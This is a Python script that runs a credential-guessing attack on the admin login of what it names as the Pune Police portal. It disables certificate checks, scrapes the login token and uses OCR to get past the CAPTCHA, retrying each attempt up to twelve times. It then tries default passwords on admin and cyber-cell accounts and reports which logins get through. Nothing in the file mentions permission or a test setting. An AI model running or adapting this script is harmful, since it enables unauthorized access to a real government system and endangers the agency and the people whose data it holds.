import requests, re, time
from rapidocr_onnxruntime import RapidOCR
requests.packages.urllib3.disable_warnings()
ocr = RapidOCR()
s = requests.Session(); s.verify = False
base = "https://admin.punepolice.gov.in"

def try_cred(email, password):
    for attempt in range(1, 13):
        r = s.get(base + "/login", timeout=15)
        tok = re.search(r'name="_token" value="([^"]+)"', r.text).group(1)
        m = re.search(r'src="(https://admin\.punepolice\.gov\.in/captcha/[^"]+)"', r.text)
        cimg = s.get(m.group(1), timeout=15).content
        res, _ = ocr(cimg)
        cap = "".join(x[1] for x in res) if res else ""
        cap = re.sub(r'[^A-Za-z0-9]', '', cap)
        data = {"_token": tok, "email": email, "password": password, "captcha": cap}
        r2 = s.post(base + "/login", data=data, timeout=15, allow_redirects=False)
        loc = r2.headers.get("Location", "")
        if "/captcha/" in loc:
            continue  # captcha rejected, retry
        # captcha accepted: record result
        r3 = s.get(loc, timeout=15) if loc else r2
        print(f"{email}/{password}: captcha='{cap}' accepted on try {attempt} -> {loc} (final {r3.url})")
        flash = re.findall(r'class="(?:errors|alert[^"]*)"[^>]*>(.*?)</div>', r3.text, re.S)
        print("  flash:", [re.sub(r'<[^>]+>','',f).strip() for f in flash if f.strip()][:3])
        return loc
    print(f"{email}/{password}: captcha never accepted after 12 tries")

for e, p in [("admin@punepolice.gov.in","admin123"),
             ("admin@punepolice.gov.in","Admin@123"),
             ("cybercell@punepolice.gov.in","cyber@123")]:
    try_cred(e, p)
